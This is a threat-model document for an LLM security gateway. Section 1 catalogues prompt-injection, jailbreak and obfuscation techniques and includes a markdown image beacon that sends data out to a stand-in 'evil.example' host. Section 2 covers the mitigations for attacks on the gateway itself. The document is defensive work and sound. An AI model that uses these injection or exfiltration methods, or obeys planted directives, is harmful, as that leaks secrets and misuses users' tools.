# Threat Model: GuardRail Gate

This document covers both **LLM application threats** GuardRail Gate defends against and **threats targeting GuardRail Gate itself** as a security-critical inline proxy.

---

## 1. Protected LLM Workload Threats (In-Scope)

1. **Direct Prompt Injection**
   - *Vectors*: Instruction override, system-role reset, fake developer/system tags inside user text.
   - *Controls*: Layer 0 canonicalization, Layer 1 role-tag & override rules, Layer 2 ML + attack vector similarity, Layer 3 judge.
2. **Indirect Prompt Injection**
   - *Vectors*: Malicious directives embedded in retrieved RAG chunks, web snippets, emails, PDFs, or tool responses.
   - *Controls*: Provenance trust labels (`retrieved`, `tool`) with elevated risk weighting, HTML/Markdown hidden-text extraction in Layer 0, Layer 4 spotlighting/datamarking.
3. **Jailbreaks**
   - *Vectors*: Persona adoption, hypothetical framing, few-shot/many-shot conditioning, multi-turn gradual escalation, payload splitting across turns.
   - *Controls*: Layer 2 semantic classifier + FAISS similarity, cross-turn sliding concatenation and escalation slope tracking.
4. **Obfuscation & Smuggling**
   - *Vectors*: Nested Base64/Hex/ROT13/URL encodings, zero-width characters, Unicode bidi overrides, homoglyph confusables, leetspeak, HTML comments / hidden markdown.
   - *Controls*: Layer 0 bounded recursive decoder, NFKC + confusable folding, invisible character stripping, transform-anomaly feature signals.
5. **System-Prompt Extraction & Exfiltration**
   - *Vectors*: Prompt-leakage elicitation, markdown image beacons (`![img](https://evil.example/?d=...)`), clickable exfil links, encoded secrets in assistant responses.
   - *Controls*: Layer 4 per-request HMAC canary injection, Layer 5 output & SSE streaming lookback firewall.
6. **Tool / Agent Abuse**
   - *Vectors*: Untrusted inputs coercing privileged tool calls (`shell`, `http`, `delete`, `sql`, `send_email`).
   - *Controls*: Layer 1/2 tool-coercion heuristics and intent signals, Layer 4 untrusted-content isolation.

---

## 2. Security of GuardRail Gate Itself

### 2.1 Trust Boundaries
- **Boundary A (Caller -> Gateway)**: Untrusted user prompts, headers, and arbitrary JSON payloads.
- **Boundary B (Upstream / Judge Responses -> Gateway)**: External LLM outputs that may contain leaked canaries, PII, or malformed SSE chunks.
- **Boundary C (Admin / Policy Config -> Gateway)**: YAML rules, policy edits, allow/deny entries, and upstream URLs.

### 2.2 Threat Mitigations Implemented in the Gateway
| Attack Surface | Threat | Mitigation |
| --- | --- | --- |
| Request Ingestion | Memory exhaustion / huge prompt DoS | Hard request body & character caps (`GUARDRAILGATE_MAX_INPUT_BYTES`, default `262144` bytes) enforced before normalization. |
| Layer 0 Decoder | Compression / nested-encoding bomb | `max_decode_depth=3`, `max_expansion_ratio=4.0`, `max_decoded_bytes=524288`. Exceeding bounds stops decoding and flags `obfuscation.decode_limit_exceeded`. |
| Layer 1 Regex Rules | ReDoS (catastrophic backtracking) | Use `regex` timeout enforcement (`per_rule_timeout_ms`) + static complexity/nested-quantifier linting in rule loader and CI tests. |
| Layer 3 Judge | Prompt injection inside inspected payload | Wrap candidate text in random per-call hex nonce tags (`<DATA_NONCE_...>`) and strictly parse fixed JSON fields; clamp output scores to `[0, 1]`. |
| Audit & Logging | PII / secret leakage or log forging | Strip control chars/newlines from log fields; store SHA-256 salted content hashes + PII-redacted snippets by default (`audit_redact_content: true`); never log API keys or canary values. |
| Rate Limiting & Tenants | Brute-force / cross-tenant abuse | API keys stored only as SHA-256 digests (`hmac.compare_digest` verification); per-tenant sliding-window rate limits. |
| Upstream / Judge URLs | SSRF via misconfigured or API-supplied URLs | Validate URLs against HTTP/HTTPS scheme and optional `GUARDRAILGATE_ALLOWED_UPSTREAM_HOSTS` / private-IP rejection guard. |
| Supply Chain | Vulnerable dependencies | Pinned lock/constraint manifests, `pip-audit` + CycloneDX SBOM generation in GitHub Actions CI. |
